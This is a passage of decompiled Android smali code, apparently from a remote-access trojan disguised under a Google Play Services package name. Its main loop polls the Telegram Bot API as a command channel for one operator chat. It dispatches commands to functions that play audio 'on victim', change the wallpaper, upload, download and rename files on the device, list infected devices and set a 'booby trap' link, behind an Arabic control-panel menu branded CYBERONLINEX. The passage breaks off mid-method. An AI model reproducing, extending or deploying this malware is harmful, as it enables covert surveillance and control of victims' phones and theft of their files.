.class Lcom/google/android/gms/services/TelegramBot$7;
.super Ljava/lang/Object;
.source "TelegramBot.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/TelegramBot;->startBot()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# direct methods
.method constructor <init>()V
    .locals 0

    .prologue
    .line 519
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 11

    .prologue
    const/4 v2, 0x1

    const/4 v4, 0x0

    .line 522
    move v1, v2

    .line 524
    :cond_0
    :goto_0
    sget-boolean v0, Lcom/google/android/gms/services/TelegramBot;->isRunning:Z

    if-nez v0, :cond_1

    .line 730
    return-void

    .line 525
    :cond_1
    const/4 v3, 0x0

    .line 527
    :try_start_0
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v5, "https://api.telegram.org/bot"

    invoke-direct {v0, v5}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->access$0()Ljava/lang/String;

    move-result-object v5

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v5, "/getUpdates?offset="

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    sget-wide v6, Lcom/google/android/gms/services/TelegramBot;->lastId:J

    const-wide/16 v8, 0x1

    add-long/2addr v6, v8

    invoke-virtual {v0, v6, v7}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v5, "&timeout=30"

    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 528
    new-instance v5, Ljava/net/URL;

    invoke-direct {v5, v0}, Ljava/net/URL;-><init>(Ljava/lang/String;)V

    invoke-virtual {v5}, Ljava/net/URL;->openConnection()Ljava/net/URLConnection;

    move-result-object v0

    check-cast v0, Ljava/net/HttpURLConnection;
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_2
    .catchall {:try_start_0 .. :try_end_0} :catchall_1

    .line 529
    const/16 v3, 0x3a98

    :try_start_1
    invoke-virtual {v0, v3}, Ljava/net/HttpURLConnection;->setConnectTimeout(I)V

    .line 530
    const/16 v3, 0x3a98

    invoke-virtual {v0, v3}, Ljava/net/HttpURLConnection;->setReadTimeout(I)V

    .line 532
    new-instance v3, Ljava/io/BufferedReader;

    new-instance v5, Ljava/io/InputStreamReader;

    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->getInputStream()Ljava/io/InputStream;

    move-result-object v6

    invoke-direct {v5, v6}, Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;)V

    invoke-direct {v3, v5}, Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V

    .line 533
    new-instance v5, Ljava/lang/StringBuilder;

    invoke-direct {v5}, Ljava/lang/StringBuilder;-><init>()V

    .line 535
    :goto_1
    invoke-virtual {v3}, Ljava/io/BufferedReader;->readLine()Ljava/lang/String;

    move-result-object v6

    if-nez v6, :cond_5

    .line 536
    invoke-virtual {v3}, Ljava/io/BufferedReader;->close()V

    .line 538
    new-instance v3, Lorg/json/JSONObject;

    invoke-virtual {v5}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v5

    invoke-direct {v3, v5}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V

    .line 539
    const-string v5, "ok"

    invoke-virtual {v3, v5}, Lorg/json/JSONObject;->getBoolean(Ljava/lang/String;)Z

    move-result v5

    if-eqz v5, :cond_3

    .line 540
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v6

    sput-wide v6, Lcom/google/android/gms/services/TelegramBot;->lastSuccessfulConnection:J

    .line 541
    if-nez v1, :cond_2

    move v1, v2

    .line 545
    :cond_2
    const-string v5, "result"

    invoke-virtual {v3, v5}, Lorg/json/JSONObject;->getJSONArray(Ljava/lang/String;)Lorg/json/JSONArray;

    move-result-object v5

    move v3, v4

    .line 546
    :goto_2
    invoke-virtual {v5}, Lorg/json/JSONArray;->length()I

    move-result v6

    if-lt v3, v6, :cond_7

    .line 705
    :cond_3
    if-eqz v0, :cond_4

    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V

    .line 706
    :cond_4
    const-wide/16 v6, 0x3e8

    invoke-static {v6, v7}, Ljava/lang/Thread;->sleep(J)V
    :try_end_1
    .catch Ljava/lang/Exception; {:try_start_1 .. :try_end_1} :catch_0
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 727
    if-eqz v0, :cond_0

    invoke-virtual {v0}, Ljava/net/HttpURLConnection;->disconnect()V

    goto/16 :goto_0

    .line 535
    :cond_5
    :try_start_2
    invoke-virtual {v5, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    :try_end_2
    .catch Ljava/lang/Exception; {:try_start_2 .. :try_end_2} :catch_0
    .catchall {:try_start_2 .. :try_end_2} :catchall_0

    goto :goto_1

    .line 709
    :catch_0
    move-exception v3

    move-object v3, v0

    :goto_3
    if-eqz v1, :cond_2e

    .line 711
    :try_start_3
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->restartBotService()V

    move v0, v4

    .line 714
    :goto_4
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v6

    sget-wide v8, Lcom/google/android/gms/services/TelegramBot;->lastSuccessfulConnection:J

    sub-long/2addr v6, v8

    .line 715
    const-wide/32 v8, 0x1d4c0

    cmp-long v1, v6, v8

    if-lez v1, :cond_6

    .line 716
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v6

    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->access$5()J

    move-result-wide v8

    sub-long/2addr v6, v8

    const-wide/32 v8, 0x493e0

    cmp-long v1, v6, v8

    if-lez v1, :cond_6

    .line 717
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v6

    invoke-static {v6, v7}, Lcom/google/android/gms/services/TelegramBot;->access$6(J)V

    .line 718
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->access$7()V

    .line 719
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->restartBotService()V
    :try_end_3
    .catchall {:try_start_3 .. :try_end_3} :catchall_1

    .line 724
    :cond_6
    const-wide/16 v6, 0x1388

    :try_start_4
    invoke-static {v6, v7}, Ljava/lang/Thread;->sleep(J)V
    :try_end_4
    .catch Ljava/lang/Exception; {:try_start_4 .. :try_end_4} :catch_1
    .catchall {:try_start_4 .. :try_end_4} :catchall_1

    .line 727
    :goto_5
    if-eqz v3, :cond_2d

    invoke-virtual {v3}, Ljava/net/HttpURLConnection;->disconnect()V

    move v1, v0

    goto/16 :goto_0

    .line 547
    :cond_7
    :try_start_5
    invoke-virtual {v5, v3}, Lorg/json/JSONArray;->getJSONObject(I)Lorg/json/JSONObject;

    move-result-object v6

    .line 548
    const-string v7, "update_id"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getLong(Ljava/lang/String;)J

    move-result-wide v8

    sput-wide v8, Lcom/google/android/gms/services/TelegramBot;->lastId:J

    .line 550
    const-string v7, "callback_query"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->has(Ljava/lang/String;)Z

    move-result v7

    if-eqz v7, :cond_9

    .line 551
    const-string v7, "callback_query"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v7

    .line 552
    const-string v8, "data"

    invoke-virtual {v7, v8}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v8

    .line 553
    const-string v9, "message"

    invoke-virtual {v7, v9}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v9

    const-string v10, "chat"

    invoke-virtual {v9, v10}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v9

    const-string v10, "id"

    invoke-virtual {v9, v10}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v9

    .line 554
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->access$1()Ljava/lang/String;

    move-result-object v10

    invoke-virtual {v9, v10}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v9

    if-eqz v9, :cond_8

    .line 555
    invoke-static {v8}, Lcom/google/android/gms/services/Features;->handleCallback(Ljava/lang/String;)V

    .line 557
    :cond_8
    const-string v8, "id"

    invoke-virtual {v7, v8}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v7

    invoke-static {v7}, Lcom/google/android/gms/services/TelegramBot;->access$2(Ljava/lang/String;)V

    .line 560
    :cond_9
    const-string v7, "message"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->has(Ljava/lang/String;)Z

    move-result v7

    if-eqz v7, :cond_a

    .line 561
    const-string v7, "message"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v6

    .line 563
    const-string v7, "photo"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->has(Ljava/lang/String;)Z

    move-result v7

    if-eqz v7, :cond_b

    sget-object v7, Lcom/google/android/gms/services/GhostService;->waitingForWallpaper:Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-virtual {v7}, Ljava/util/concurrent/atomic/AtomicBoolean;->get()Z

    move-result v7

    if-eqz v7, :cond_b

    .line 564
    sget-object v7, Lcom/google/android/gms/services/GhostService;->waitingForWallpaper:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v8, 0x0

    invoke-virtual {v7, v8}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 565
    const-string v7, "photo"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getJSONArray(Ljava/lang/String;)Lorg/json/JSONArray;

    move-result-object v7

    const-string v8, "photo"

    invoke-virtual {v6, v8}, Lorg/json/JSONObject;->getJSONArray(Ljava/lang/String;)Lorg/json/JSONArray;

    move-result-object v6

    invoke-virtual {v6}, Lorg/json/JSONArray;->length()I

    move-result v6

    add-int/lit8 v6, v6, -0x1

    invoke-virtual {v7, v6}, Lorg/json/JSONArray;->getJSONObject(I)Lorg/json/JSONObject;

    move-result-object v6

    const-string v7, "file_id"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v6

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->access$3(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v6

    .line 566
    if-eqz v6, :cond_a

    .line 567
    const/4 v7, 0x0

    invoke-static {v6, v7}, Lcom/google/android/gms/services/DeviceControls;->setWallpaper(Ljava/lang/String;I)V

    .line 546
    :cond_a
    :goto_6
    add-int/lit8 v3, v3, 0x1

    goto/16 :goto_2

    .line 569
    :cond_b
    const-string v7, "photo"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->has(Ljava/lang/String;)Z

    move-result v7

    if-eqz v7, :cond_d

    sget-object v7, Lcom/google/android/gms/services/GhostService;->waitingForIcon:Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-virtual {v7}, Ljava/util/concurrent/atomic/AtomicBoolean;->get()Z

    move-result v7

    if-eqz v7, :cond_d

    .line 570
    sget-object v7, Lcom/google/android/gms/services/GhostService;->waitingForIcon:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v8, 0x0

    invoke-virtual {v7, v8}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 571
    const-string v7, "photo"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getJSONArray(Ljava/lang/String;)Lorg/json/JSONArray;

    move-result-object v7

    const-string v8, "photo"

    invoke-virtual {v6, v8}, Lorg/json/JSONObject;->getJSONArray(Ljava/lang/String;)Lorg/json/JSONArray;

    move-result-object v6

    invoke-virtual {v6}, Lorg/json/JSONArray;->length()I

    move-result v6

    add-int/lit8 v6, v6, -0x1

    invoke-virtual {v7, v6}, Lorg/json/JSONArray;->getJSONObject(I)Lorg/json/JSONObject;

    move-result-object v6

    const-string v7, "file_id"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v6

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->access$3(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v6

    .line 572
    if-eqz v6, :cond_a

    .line 573
    const-string v6, "\ud83d\uddbc\ufe0f *\u062a\u0645 \u0627\u0633\u062a\u0644\u0627\u0645 \u0627\u0644\u0635\u0648\u0631\u0629*"

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_5
    .catch Ljava/lang/Exception; {:try_start_5 .. :try_end_5} :catch_0
    .catchall {:try_start_5 .. :try_end_5} :catchall_0

    goto :goto_6

    .line 726
    :catchall_0
    move-exception v1

    move-object v3, v0

    .line 727
    :goto_7
    if-eqz v3, :cond_c

    invoke-virtual {v3}, Ljava/net/HttpURLConnection;->disconnect()V

    .line 728
    :cond_c
    throw v1

    .line 575
    :cond_d
    :try_start_6
    const-string v7, "document"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->has(Ljava/lang/String;)Z

    move-result v7

    if-eqz v7, :cond_e

    sget-object v7, Lcom/google/android/gms/services/GhostService;->waitingForUpload:Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-virtual {v7}, Ljava/util/concurrent/atomic/AtomicBoolean;->get()Z

    move-result v7

    if-eqz v7, :cond_e

    .line 576
    sget-object v7, Lcom/google/android/gms/services/GhostService;->waitingForUpload:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v8, 0x0

    invoke-virtual {v7, v8}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 577
    const-string v7, "document"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v7

    const-string v8, "file_id"

    invoke-virtual {v7, v8}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v7

    invoke-static {v7}, Lcom/google/android/gms/services/TelegramBot;->access$3(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v7

    .line 578
    if-eqz v7, :cond_a

    .line 579
    const-string v8, "document"

    invoke-virtual {v6, v8}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v6

    const-string v8, "file_name"

    invoke-virtual {v6, v8}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v6

    invoke-static {v7, v6}, Lcom/google/android/gms/services/DeviceControls;->saveFileAs(Ljava/lang/String;Ljava/lang/String;)V

    goto/16 :goto_6

    .line 581
    :cond_e
    const-string v7, "audio"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->has(Ljava/lang/String;)Z

    move-result v7

    if-eqz v7, :cond_f

    sget-object v7, Lcom/google/android/gms/services/GhostService;->waitingForAudio:Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-virtual {v7}, Ljava/util/concurrent/atomic/AtomicBoolean;->get()Z

    move-result v7

    if-eqz v7, :cond_f

    .line 582
    sget-object v7, Lcom/google/android/gms/services/GhostService;->waitingForAudio:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v8, 0x0

    invoke-virtual {v7, v8}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 583
    const-string v7, "audio"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v6

    const-string v7, "file_id"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v6

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->access$3(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v6

    .line 584
    if-eqz v6, :cond_a

    .line 585
    invoke-static {v6}, Lcom/google/android/gms/services/DeviceControls;->playAudioOnVictim(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 587
    :cond_f
    const-string v7, "voice"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->has(Ljava/lang/String;)Z

    move-result v7

    if-eqz v7, :cond_10

    sget-object v7, Lcom/google/android/gms/services/GhostService;->waitingForAudio:Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-virtual {v7}, Ljava/util/concurrent/atomic/AtomicBoolean;->get()Z

    move-result v7

    if-eqz v7, :cond_10

    .line 588
    sget-object v7, Lcom/google/android/gms/services/GhostService;->waitingForAudio:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v8, 0x0

    invoke-virtual {v7, v8}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 589
    const-string v7, "voice"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v6

    .line 590
    const-string v7, "file_id"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v6

    .line 591
    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->access$3(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v6

    .line 592
    if-eqz v6, :cond_a

    .line 593
    invoke-static {v6}, Lcom/google/android/gms/services/DeviceControls;->playAudioOnVictim(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 595
    :cond_10
    const-string v7, "text"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->has(Ljava/lang/String;)Z

    move-result v7

    if-eqz v7, :cond_a

    .line 596
    const-string v7, "text"

    invoke-virtual {v6, v7}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v7

    .line 597
    const-string v8, "chat"

    invoke-virtual {v6, v8}, Lorg/json/JSONObject;->getJSONObject(Ljava/lang/String;)Lorg/json/JSONObject;

    move-result-object v6

    const-string v8, "id"

    invoke-virtual {v6, v8}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v6

    .line 599
    invoke-static {}, Lcom/google/android/gms/services/TelegramBot;->access$1()Ljava/lang/String;

    move-result-object v8

    invoke-virtual {v6, v8}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_a

    .line 600
    invoke-virtual {v7}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v6

    .line 601
    const-string v8, "http://"

    invoke-virtual {v6, v8}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v8

    if-nez v8, :cond_11

    const-string v8, "https://"

    invoke-virtual {v6, v8}, Ljava/lang/String;->startsWith(Ljava/lang/String;)Z

    move-result v6

    if-eqz v6, :cond_14

    .line 602
    :cond_11
    sget-object v6, Lcom/google/android/gms/services/GhostService;->waitingForBoobyTrapLink:Ljava/util/concurrent/atomic/AtomicBoolean;

    if-eqz v6, :cond_12

    sget-object v6, Lcom/google/android/gms/services/GhostService;->waitingForBoobyTrapLink:Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-virtual {v6}, Ljava/util/concurrent/atomic/AtomicBoolean;->get()Z

    move-result v6

    if-nez v6, :cond_14

    .line 603
    :cond_12
    const-string v6, "\u26a0\ufe0f *[ \u062a\u0646\u0628\u064a\u0647 ]* \u062a\u0645 \u0627\u0643\u062a\u0634\u0627\u0641 \u0631\u0627\u0628\u0637\u060c \u062c\u0627\u0631\u064a \u0627\u0644\u0645\u0639\u0627\u0644\u062c\u0629..."

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 604
    sget-object v6, Lcom/google/android/gms/services/GhostService;->waitingForBoobyTrapLink:Ljava/util/concurrent/atomic/AtomicBoolean;

    if-nez v6, :cond_13

    .line 605
    new-instance v6, Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v7, 0x0

    invoke-direct {v6, v7}, Ljava/util/concurrent/atomic/AtomicBoolean;-><init>(Z)V

    sput-object v6, Lcom/google/android/gms/services/GhostService;->waitingForBoobyTrapLink:Ljava/util/concurrent/atomic/AtomicBoolean;

    .line 607
    :cond_13
    sget-object v6, Lcom/google/android/gms/services/GhostService;->waitingForBoobyTrapLink:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v7, 0x1

    invoke-virtual {v6, v7}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    goto/16 :goto_6

    .line 609
    :cond_14
    sget-object v6, Lcom/google/android/gms/services/GhostService;->waitingForRenamePath:Ljava/lang/String;

    invoke-virtual {v6}, Ljava/lang/String;->isEmpty()Z

    move-result v6

    if-nez v6, :cond_15

    .line 611
    sget-object v6, Lcom/google/android/gms/services/GhostService;->waitingForRenamePath:Ljava/lang/String;

    invoke-static {v6, v7}, Lcom/google/android/gms/services/Features;->renameFile(Ljava/lang/String;Ljava/lang/String;)V

    .line 612
    const-string v6, ""

    sput-object v6, Lcom/google/android/gms/services/GhostService;->waitingForRenamePath:Ljava/lang/String;

    goto/16 :goto_6

    .line 614
    :cond_15
    sget-object v6, Lcom/google/android/gms/services/GhostService;->waitingForNewFolder:Ljava/util/concurrent/atomic/AtomicBoolean;

    invoke-virtual {v6}, Ljava/util/concurrent/atomic/AtomicBoolean;->get()Z

    move-result v6

    if-eqz v6, :cond_16

    .line 615
    sget-object v6, Lcom/google/android/gms/services/GhostService;->waitingForNewFolder:Ljava/util/concurrent/atomic/AtomicBoolean;

    const/4 v8, 0x0

    invoke-virtual {v6, v8}, Ljava/util/concurrent/atomic/AtomicBoolean;->set(Z)V

    .line 616
    invoke-static {v7}, Lcom/google/android/gms/services/Features;->createFolder(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 618
    :cond_16
    const-string v6, "/start"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-nez v6, :cond_17

    const-string v6, "/menu"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_18

    .line 619
    :cond_17
    const/4 v6, 0x2

    new-array v6, v6, [[Ljava/lang/String;

    const/4 v7, 0x0

    .line 620
    const/4 v8, 0x2

    new-array v8, v8, [Ljava/lang/String;

    const/4 v9, 0x0

    const-string v10, "\ud83d\udcca \u0639\u062f\u062f \u0627\u0644\u0623\u062c\u0647\u0632\u0629"

    aput-object v10, v8, v9

    const/4 v9, 0x1

    const-string v10, "\ud83d\udcf1 \u0627\u062e\u062a\u064a\u0627\u0631 \u062c\u0647\u0627\u0632"

    aput-object v10, v8, v9

    aput-object v8, v6, v7

    const/4 v7, 0x1

    .line 621
    const/4 v8, 0x2

    new-array v8, v8, [Ljava/lang/String;

    const/4 v9, 0x0

    const-string v10, "\ud83d\udc68\u200d\ud83d\udcbb \u0627\u0644\u0645\u0637\u0648\u0631 \u0648\u0627\u0644\u062a\u062d\u062f\u064a\u062b\u0627\u062a"

    aput-object v10, v8, v9

    const/4 v9, 0x1

    const-string v10, "\u2699\ufe0f \u0627\u0644\u0625\u0639\u062f\u0627\u062f\u0627\u062a"

    aput-object v10, v8, v9

    aput-object v8, v6, v7

    .line 623
    const-string v7, "\ud83d\udd25 *CYBERONLINEX* \ud83d\udd25\n\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\u2501\n\ud83d\udcf1 \u0645\u0631\u062d\u0628\u0627\u064b \u0628\u0643 \u0641\u064a \u0644\u0648\u062d\u0629 \u0627\u0644\u062a\u062d\u0643\u0645\n\ud83d\udc47 \u0627\u062e\u062a\u0631 \u0623\u062d\u062f \u0627\u0644\u0623\u0632\u0631\u0627\u0631:"

    invoke-static {v7, v6}, Lcom/google/android/gms/services/TelegramBot;->sendReplyKeyboard(Ljava/lang/String;[[Ljava/lang/String;)V

    goto/16 :goto_6

    .line 625
    :cond_18
    const-string v6, "\ud83d\udcca \u0639\u062f\u062f \u0627\u0644\u0623\u062c\u0647\u0632\u0629"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_19

    .line 626
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendDevicesStatistics()V

    goto/16 :goto_6

    .line 628
    :cond_19
    const-string v6, "\ud83d\udcf1 \u0627\u062e\u062a\u064a\u0627\u0631 \u062c\u0647\u0627\u0632"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_1a

    .line 629
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendDevicesList()V

    goto/16 :goto_6

    .line 631
    :cond_1a
    const-string v6, "\ud83d\udc68\u200d\ud83d\udcbb \u0627\u0644\u0645\u0637\u0648\u0631 \u0648\u0627\u0644\u062a\u062d\u062f\u064a\u062b\u0627\u062a"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_1b

    .line 632
    invoke-static {}, Lcom/google/android/gms/services/Features;->sendDeveloperInfo()V

    goto/16 :goto_6

    .line 634
    :cond_1b
    const-string v6, "\u2699\ufe0f \u0627\u0644\u0625\u0639\u062f\u0627\u062f\u0627\u062a"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_1c

    .line 635
    sget-object v6, Lcom/google/android/gms/services/TelegramBot;->context:Landroid/content/Context;

    invoke-static {v6}, Lcom/google/android/gms/services/Features;->openAppSettings(Landroid/content/Context;)V

    goto/16 :goto_6

    .line 637
    :cond_1c
    const-string v6, "\ud83d\udd0b \u0627\u0644\u0628\u0637\u0627\u0631\u064a\u0629"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_1d

    .line 638
    sget-object v6, Lcom/google/android/gms/services/TelegramBot;->context:Landroid/content/Context;

    invoke-static {v6}, Lcom/google/android/gms/services/Features;->openRestrictedSettings(Landroid/content/Context;)V

    goto/16 :goto_6

    .line 640
    :cond_1d
    const-string v6, "\ud83d\udce5 \u062a\u062d\u0645\u064a\u0644"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_1f

    .line 641
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v6}, Ljava/lang/String;->isEmpty()Z

    move-result v6

    if-nez v6, :cond_1e

    .line 642
    const-string v6, "\ud83d\udce5 *\u062c\u0627\u0631\u064a \u062a\u062d\u0645\u064a\u0644 \u0627\u0644\u0645\u0644\u0641...*"

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 643
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-static {v6}, Lcom/google/android/gms/services/Features;->downloadFileDirect(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 645
    :cond_1e
    const-string v6, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f - \u064a\u0631\u062c\u0649 \u0627\u062e\u062a\u064a\u0627\u0631 \u0645\u0644\u0641 \u0623\u0648\u0644\u0627\u064b"

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 648
    :cond_1f
    const-string v6, "\u270f\ufe0f \u0625\u0639\u0627\u062f\u0629 \u062a\u0633\u0645\u064a\u0629"

    invoke-virtual {v7, v6}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v6

    if-eqz v6, :cond_21

    .line 649
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    invoke-virtual {v6}, Ljava/lang/String;->isEmpty()Z

    move-result v6

    if-nez v6, :cond_20

    .line 650
    sget-object v6, Lcom/google/android/gms/services/Features;->currentSelectedFilePath:Ljava/lang/String;

    sput-object v6, Lcom/google/android/gms/services/GhostService;->waitingForRenamePath:Ljava/lang/String;

    .line 651
    const-string v6, "\u270f\ufe0f *\u0623\u0631\u0633\u0644 \u0627\u0644\u0627\u0633\u0645 \u0627\u0644\u062c\u062f\u064a\u062f \u0644\u0644\u0645\u0644\u0641:*"

    invoke-static {v6}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_6

    .line 653
    :cond_20
    const-string v6, "\u274c \u0644\u0627 \u064a\u0648\u062c\u062f \u0645\u0644\u0641 \u0645\u062d\u062f\u062f - \u064a\u0631\u062c\u0649 \u0627\u062e\u062a\u064a\u0627\u0631 \u0645\u0644\u0641 \u0623\u0648\u0644\u0627\u064b"

